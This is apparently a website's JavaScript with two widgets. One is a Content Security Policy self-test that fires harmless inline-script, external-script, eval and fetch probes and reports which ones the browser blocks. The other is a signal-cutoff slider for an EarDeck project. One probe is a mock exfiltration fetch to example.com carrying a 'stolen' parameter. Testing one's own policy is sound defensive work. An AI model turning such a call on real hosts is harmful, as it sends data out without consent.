// Attack test: same probes as the live security.js. The verdict comes from the browser's securitypolicyviolation event.
(() => {
  const btn = document.querySelector('[data-lab-run]');
  const lanes = [...document.querySelectorAll('.lanes li')];
  const summary = document.querySelector('[data-lab-summary]');
  const calm = matchMedia('(prefers-reduced-motion: reduce)').matches;
  const wait = ms => new Promise(r => setTimeout(r, ms));
  const script = set => { const s = document.createElement('script'); set(s); document.body.append(s); s.remove(); };
  const outside = v => new URL(v.blockedURI, location.href).origin === 'https://example.com';
  const isScript = v => v.effectiveDirective.startsWith('script-src');
  // attack: what gets tried. match: is this violation ours? Each attack only counts its own.
  const probes = [
    { attack: () => script(s => { s.textContent = 'window.cspProbeRan = true;'; }), match: v => isScript(v) && v.blockedURI === 'inline' },
    { attack: () => script(s => { s.src = 'https://example.com/probe.js'; }), match: v => isScript(v) && outside(v) },
    { attack: () => { try { (0, eval)('window.cspProbeRan = true;'); } catch { /* blocked */ } }, match: v => isScript(v) && v.blockedURI !== 'inline' && !outside(v) },
    { attack: () => { fetch('https://example.com/probe?stolen=nothing', { mode: 'no-cors' }).then(() => { window.cspProbeRan = true; }, () => {}); }, match: v => v.effectiveDirective === 'connect-src' && outside(v) },
  ];
  // Resolves to the violation, or null if the browser never reported one.
  const run = ({ attack, match }) => new Promise(done => {
    const finish = v => { clearTimeout(t); document.removeEventListener('securitypolicyviolation', hit); done(v); };
    const hit = e => { if (match(e)) finish(e); };
    const t = setTimeout(() => finish(null), 2500);
    document.addEventListener('securitypolicyviolation', hit);
    window.cspProbeRan = false;
    attack();
  });
  btn.addEventListener('click', async () => {
    btn.disabled = true;
    for (const lane of lanes) { lane.className = ''; lane.querySelector('em').textContent = 'Ready'; }
    await wait(60);
    let blocked = 0;
    for (const [i, lane] of lanes.entries()) {
      lane.classList.add('go');
      const [v] = await Promise.all([run(probes[i]), wait(calm ? 0 : 560)]);
      if (v) blocked++;
      const ran = !v && window.cspProbeRan;
      lane.classList.add(v ? 'blocked' : ran ? 'passed' : 'unsure');
      lane.querySelector('em').textContent = v ? `Blocked by ${v.effectiveDirective}` : ran ? 'Got through' : 'No answer';
    }
    summary.textContent = `${blocked} of ${lanes.length} blocked by your browser, using this site\u2019s own rules.`;
    summary.classList.add('done');
    btn.textContent = 'Run them again';
    btn.disabled = false;
  });
})();

// EarDeck cutoff. Numbers come from the EarDeck 0.1.1 changelog: worn -66 to -77, far away about -90, old -75, new -85.
(() => {
  const input = document.querySelector('#cutoff');
  const q = s => document.querySelector(s);
  const MIN = 62, MAX = 94, WORN = [66, 77], FAR = [88, 92];
  const inside = ([a, b], v) => Math.min(1, Math.max(0, (v - a) / (b - a)));
  const set = (el, text, cls) => { el.textContent = text; el.className = cls; };
  const draw = () => {
    const v = +input.value, worn = inside(WORN, v), far = inside(FAR, v);
    q('.area').style.setProperty('--cut', (v - MIN) / (MAX - MIN) * 100);
    q('.band.worn').style.setProperty('--in', worn);
    q('.band.far').style.setProperty('--in', far);
    q('[data-cut]').textContent = `-${v} dBm`;
    input.setAttribute('aria-valuetext', `-${v} dBm`);
    set(q('[data-battery]'), worn === 1 ? '85%' : worn > 0 ? 'Drops to "--"' : '--', worn === 1 ? 'good' : 'bad');
    set(q('[data-far]'), far > 0 ? 'Getting in' : 'Ignored', far > 0 ? 'bad' : 'good');
    const verdict =
      v === 75 ? 'This is where I had it. Part of your own signal gets ignored.'
      : v === 85 ? 'This is where I moved it. Your AirPods always get through, with room to spare on both sides.'
      : far > 0 ? 'Too loose. Now it listens to devices that are nowhere near you.'
      : worn === 0 ? 'Too strict. It can\'t hear your AirPods at all.'
      : worn < 1 ? 'Too strict. The battery level still cuts out while you wear them.'
      : v < 80 ? 'It works, but barely. One bad angle and the battery cuts out again.'
      : 'That works. I picked -85.';
    // Only touch the live region when the message changes, so screen readers don't repeat it on every step.
    if (q('[data-verdict]').textContent !== verdict) q('[data-verdict]').textContent = verdict;
  };
  input.addEventListener('input', draw);
  q('[data-fix]').addEventListener('click', () => { input.value = 85; draw(); });
  draw();
})();
